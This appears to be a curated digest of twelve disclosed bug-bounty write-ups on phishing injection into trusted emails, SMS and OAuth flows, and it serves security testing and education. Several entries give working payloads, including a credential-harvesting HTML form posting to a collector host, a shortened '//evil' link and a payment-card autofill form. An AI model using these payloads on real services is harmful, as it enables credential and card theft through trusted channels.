# Phishing Injection — Techniques

12 step-by-step write-ups.

## This Is How Phishing Links Slip Into Trusted Business Emails

**Target:** purchase-inquiry / supplier-notification platform (company redacted)

**Severity/Bounty:** CVSS 3.1 8.1, CWE-20, disclosed

1. During an assessment, tested the buyer's purchase-inquiry form and found the product-description field accepted externally hosted URLs alongside normal text.
2. Submitted an ordinary purchase inquiry with a description containing an attacker-controlled external URL, letting the workflow process it normally.
3. Inspected the platform-generated email sent to the supplier: the submitted description and the external URL were reproduced verbatim inside the legitimate business notification.
4. Opened the link from the notification to a controlled test destination and recorded the resulting link-open events, plus IP/network and location data reported back by the destination.
5. Reported the behaviour as stored phishing injection / trusted-channel phishing (CVSS 8.1, CWE-20), with the application-level issue being user-controlled content propagated into platform-generated email.
Root cause: User-supplied URL from the inquiry description is inserted into the platform-generated HTML email without sanitisation or external-link marking.

> Source: https://medium.com/@TheWildEye/this-is-how-phishing-links-slip-into-trusted-business-emails-c44cb79890f8

---

## Email HTML Injection in a Helpdesk Ticket Leading to Account Takeover via Credential Phishing

**Target:** Self-hosted helpdesk (help.target.com, redacted)

1. Enumerate subdomains of a wildcard scope; find help.target.com with a public ticket form (requester email, name, subject, description).
2. Put the victim's email in the requester field and an HTML payload in the subject; the notification email renders the subject as HTML.
3. First prove rendering with a link payload ("Click here to win $25"); when the victim tries to cancel the ticket the injected HTML is delivered again.
4. Escalate to credential theft with a form posting to Burp Collaborator: <form action="https://collab">Login for security:<br><label>Email:<input name="u"></label><label>Pass:<input type="password" name="p"></label><input type="submit"></form> - keep ids/values short to fit email length limits.
5. When the victim submits the fake login form the credentials arrive at the Collaborator endpoint.
Root cause: The ticket subject was interpolated into notification emails without HTML encoding, letting an attacker inject arbitrary HTML and forms into mail sent to any address.

> Source: https://medium.com/@dsmodi484/cracking-ato-via-email-html-injection-edd19c8e1b8f

---

## HTML Injection in Trip-Invitation Emails

**Target:** travel-booking web application

1. Use the "invite a user to your trip" feature: it takes a recipient email and a message.
2. Put HTML in the message field, e.g. a styled "Click The Button" link to an external site.
3. Send the invitation to the victim's email.
4. Confirm the HTML renders in the email delivered from the trusted domain — usable for phishing/credential capture.
Root cause: The trip-invitation message was inserted into the outgoing email HTML without encoding, allowing HTML injection in mail sent from the trusted domain.

> Source: https://medium.com/@gitlime71/how-i-found-html-injection-bdbbf2861d95

---

## Email HTML Injection Through a Newsletter Name Field (35-Character Limit)

**Target:** Bugcrowd program (2 domains in scope)

1. Find the newsletter/subscribe form at the bottom of the page.
2. Subscribe with a name containing HTML, e.g. `<a href=...>Click Here</a>`.
3. The confirmation email renders the name as HTML — the name is reflected unencoded.
4. If a long payload returns 403 (not WAF — a 35-character field limit), shorten it: `<a href=//evil>Please click</a>` fits within the limit.
5. Confirm the injected link renders in the email from the trusted domain.
Root cause: The newsletter name field was reflected into the confirmation email HTML without encoding; the 35-character limit only forced a shorter payload.

> Source: https://medium.com/@mohamed.yasser442200/email-html-injection-with-a-simple-tip-aeab346fbefc

---

## HTML Injection in Email via Samsung Community Private Messages

**Target:** Samsung Community portal / Gmail delivery

1. Use the private-message feature that delivers to both the Samsung Community portal and the recipient's Gmail.
2. Send a normal HTML payload in the message body — it is stored URL-encoded (`%3Cp%3Etest%3C%2Fp%3E`), so it renders as text.
3. Intercept the send request in Burp and replace the encoded body with your malicious HTML, correctly URL-encoded.
4. Send it to the victim; the message renders the injected HTML in the email/portal.
5. Use the injected link/form for phishing under the Samsung domain.
Root cause: The message body was HTML-encoded at input but the server decoded and rendered it into the email/portal HTML without sanitising the markup, so a correctly encoded payload executed as HTML.

> Source: https://cybersecuritywriteups.com/how-an-html-injection-vulnerability-in-samsung-emails-led-to-a-payday-3dcfccc12a36

---

## Hyperlink injection in invitation emails turns the product into a spam relay

**Target:** Redacted SaaS

**Severity/Bounty:** Not stated

1. Enumerate features beyond the reported DoS; the invite-by-email function stands out.
2. Put hyperlink/markup payloads into the attacker-controlled fields templated into the invitation email (inviter name, custom message, invited address).
3. Send the invite to an address you control and confirm the link renders live inside the trusted email.
4. Scale it: every invite sends attacker links from the vendor's own domain, bypassing spam filters and lending the vendor's reputation to phishing.
Root cause: User-controlled values are inserted into the HTML email template without encoding, and links inside them are neither validated nor rewritten.

> Source: https://akshayravic09yc47.medium.com/improper-input-validation-leads-to-email-spamming-5d1a53b2a579

---

## Broken vulnerability-reporting link on Fitbit after the Google acquisition

**Target:** Fitbit (Google acquisition)

**Severity/Bounty:** Not stated

1. Track acquisitions: Fitbit was acquired by Google, and the Fitbit site still tells researchers to report vulnerabilities through Bugcrowd.
2. Search the official site for the reporting link - the Bugcrowd URL is broken/available.
3. A third party could register that Bugcrowd company page and receive vulnerability reports meant for Fitbit/Google.
4. Report to the vendor: impact is interception of incoming reports plus abuse of researcher trust.
Root cause: A security-reporting channel points at an unclaimed third-party page, so an attacker can take over the intake path for vulnerability reports.

> Source: https://infosecwriteups.com/abusing-broken-link-in-fitbit-google-acquisition-to-collect-bugbounty-reports-on-behalf-of-google-5885a556eb7c

---

## HTML injection inside a quote email sent from the target's own domain

**Target:** HackerOne program (retail/e-commerce)

**Severity/Bounty:** Not stated (first valid bug)

1. The estimate feature calculates a quote and emails it to the address the user enters.
2. There is no control over the recipient, so the email can be sent to any address from target.com.
3. Product information supplied by the user is embedded into the email body without sanitisation.
4. Inject HTML into the product fields; it renders inside the email in the recipient's mail client, from the trusted domain.
Root cause: User-controlled product fields are concatenated into the HTML email body without encoding, and the recipient address is not restricted, so the vendor's domain can be used to deliver attacker markup.

> Source: https://infosecwriteups.com/html-injection-inside-email-body-the-first-bug-i-hunted-in-a-bug-bounty-platform-3c96b1e0ae9f

---

## Webmail form injection meets browser autofill - payment cards autofill where passwords do not

**Target:** Gmail (webmail HTML sanitization)

**Severity/Bounty:** stored credit-card disclosure (Google: not a security issue - rejected)

1. Gmail's sanitizer permits the <form> HTML tag in received emails - scripts are stripped, forms are not.
2. A password-harvesting form (input type=email + type=password) renders inside the email, BUT Gmail reacts: it shows the 'Be careful with this message' warning banner and disables autofill for that form.
3. The mitigations do NOT extend to payment fields: build a credit-card form (cardholder name, card number input type=number, expiry, CVV) with the form action pointing at the attacker's collector endpoint (httpbin.org/post in the PoC).
4. Victim-side precondition: a payment method saved in the browser (chrome://settings/payments).
5. When the victim opens the email, the browser's PAYMENT autofill remains enabled for the injected form - one autofill interaction populates the full stored card details and submission sends them to the attacker's endpoint.
6. Google's response: not considered a security issue (rejected).
7. Technique: (1) when testing webmail HTML sanitization, enumerate what the sanitizer strips vs keeps - forms, labels and structured inputs survive in Gmail; (2) test the AUTOFILL interaction, not just script execution: password autofill triggers the webmail's defenses while PAYMENT autofill may not - that asymmetry converts a 'mere HTML injection' into stored-card disclosure; (3) the attack needs no script at all - the form plus autofill performs the exfiltration, so any script-src CSP is irrelevant to the impact.

Root cause: Gmail's email sanitization allowed <form> elements and applied its warning-banner and autofill-disable mitigations only to password-type forms, leaving browser payment autofill enabled for injected card forms so stored credit-card data could be submitted to an attacker-controlled endpoint.

> Source: https://medium.com/@h4x0r_dz/html-form-injection-vulnerability-in-gmail-152a01f6d423

---

## Host-header poisoning of invite emails + main-domain open redirect + stored full-page-iframe HTMLi - a critical phishing funnel entirely on the trusted domain

**Target:** private HackerOne program SaaS (private invite program)

**Severity/Bounty:** critical severity (private program)

1. Collect the components separately: (a) a simple open redirect on the main domain, (b) a stored HTML injection in the notes page visible to other users, (c) host header injection on the invite-user endpoint.
2. Note the restriction: the invite endpoint's host header injection accepts only the main domain - each piece alone grades low/medium.
3. Chain the delivery: poison the invite email's link with the host header injection, pointing at the open redirect ON the main domain - the redirect satisfies the main-domain-only restriction while carrying invited users to your stored-HTMLi note page.
4. Escalate the landing page to critical: make the stored HTMLi a FULL-PAGE IFRAME - the victim sees a complete controlled page (fake company certificate, company branding, URLs) rendered under the trusted domain, not a stray injected snippet.
5. Technique: (1) an email never needs to contain markup to become a phishing vector - poisoning the LINK inside a platform-generated email (host header injection) is enough when a stored-HTMLi page exists on the same domain; (2) domain restrictions on injected host values are bypassed by chaining any open redirect that lives on the ALLOWED domain; (3) the full-page iframe is the HTMLi-to-critical escalation - it presents an entirely attacker-controlled page while the browser URL stays on the trusted domain; (4) report the composed funnel (email trust + redirect + stored injection), not the individual medium-severity pieces.

Root cause: The invite-email endpoint built its link from a client-supplied host header restricted only to the main domain, and an open redirect on that same main domain let the poisoned link carry invited users to an attacker-controlled stored-HTMLi page rendered under the trusted domain.

> Source: https://hamzadzworm.medium.com/my-secret-of-rxploiting-htmli-to-be-critical-severity-017da0a12985

---

## Client-controlled SMS link delivery (both recipient and URL) + sequential shortener codes enumerating tokenized verification pages

**Target:** bug bounty program (narrow scope, 2-3 domains; ID-verification flow with SMS secure-upload links)

**Severity/Bounty:** bounty awarded (amount unstated; mass phishing reach + verification hijack)

1. Map the ID-verification flow: checkout requires account verification; users either upload ID directly or request a "secure upload link" by SMS - POST /api/v1/verification/send-sms carries two parameters: "to_phone_number" (recipient) and "url" (the upload link).
2. Bug 1 - SMS injection: modify BOTH parameters - your own malicious URL and another user's phone number - the platform returns 200 OK and delivers YOUR link to the victim's phone from the PLATFORM's trusted SMS sender. The platform's own URL shortener wraps the link, obfuscating the destination further. With a phone-number list this is mass trusted-sender phishing.
3. Bug 2 - shortener enumeration: the platform's URL shortener emits SEQUENTIAL codes (example.com/aa, /ab, /ac, ...) - walk the sequence and collect live links, many of which are OTHER users' active ID-document submission pages (the shortener replaced the unguessable tokenized upload URLs with guessable sequential codes).
4. Chain/impact: enumerate a short code -> land on a victim's document-submission page -> upload ID documents on their behalf, hijacking their identity verification (or blocking legitimate verification).
5. Technique: (1) any send-SMS/send-email endpoint where BOTH the recipient and the payload URL/content are client-controlled is an arbitrary-content trusted-channel injection - test by changing both fields to your own values first (own phone, your callback URL) before touching other recipients; (2) a URL shortener applied to security-tokenized links (verification, reset, sharing) DESTROYS the token entropy - sequential or low-entropy short codes turn unguessable links into enumerable ones; always check the shortener's code space and sequence (aa/ab/ac patterns, base counters, timestamps); (3) the same shortener is a double vulnerability: it launders attacker links (trusted-domain + shortened) and exposes victim links (sequential enumeration).

Root cause: The verification send-sms endpoint accepted fully client-controlled recipient and URL parameters (no server-side fixing of either), and the platform's URL shortener emitted sequential codes for security-tokenized document-upload links, allowing both mass trusted-sender phishing and enumeration of other users' verification pages.

> Source: https://kingcoolvikas.medium.com/mass-message-injection-and-idor-in-account-verification-c599b729321d

---

## Text injection + missing-state OAuth = in-context phishing - login-CSRF delivers an attacker-authored system message

**Target:** NASA (Bugcrowd VDP; redacted.nasa.gov OAuth provider + redacted-research.nasa.gov consumer)

**Severity/Bounty:** accepted + NASA Letter of Recognition (elevated from NA via the chain)

1. Find a low-impact reflection: register on the OAuth-provider domain (redacted.nasa.gov) with an arbitrary username - no input validation, any text is reflected in the UI (normally NA-severity text injection).
2. Map sibling subdomains sharing the identity: recon surfaces redacted-research.nasa.gov, which welcomes 'user <username>' and offers only logout - it consumes OAuth from the provider domain (the welcome message proves which account fields propagate).
3. Check the OAuth flow for a state parameter in Burp history: absent -> the callback (/login?code=xyz) can be forced on any victim (login CSRF): a victim clicking the attacker-crafted link completes the OAuth flow and lands logged into the ATTACKER's account.
4. Chain: set the attacker account's username to the phishing message BEFORE forcing the login - e.g. 'Login Failed. Please login at malicious-research.nasa.gov/login'.
5. Deliver: victim clicks the forced-login link -> OAuth completes silently -> the site greets them with the attacker-controlled 'Login Failed' message -> the victim believes authentication failed and follows the message to a credential-harvest page mimicking the real interface.
6. Technique: (1) login CSRF is not just session-fixation-flavored noise - combined with ANY attacker-controlled content rendered in the victim's (i.e. the attacker's own) session, it becomes an in-context phishing delivery vehicle where the 'system message' appears inside the legitimate domain after a legitimate-looking flow; (2) when a platform runs an OAuth provider AND consumers on sibling subdomains, test the state parameter on every consumer; (3) the elevation argument for triage: reflection alone = NA, missing state = login CSRF, together = convincing credential phishing on a .gov research portal - report the chain, not the parts.

Root cause: The OAuth consumer accepted callback codes without a state parameter (login CSRF possible) while the OAuth provider accepted arbitrary usernames with no input validation, so a forced login could land the victim in a session displaying attacker-authored text in a trusted context.

> Source: https://insomnia-x.medium.com/how-i-chained-a-simple-text-injection-with-oauth-misconfiguration-on-nasa-497223652bde
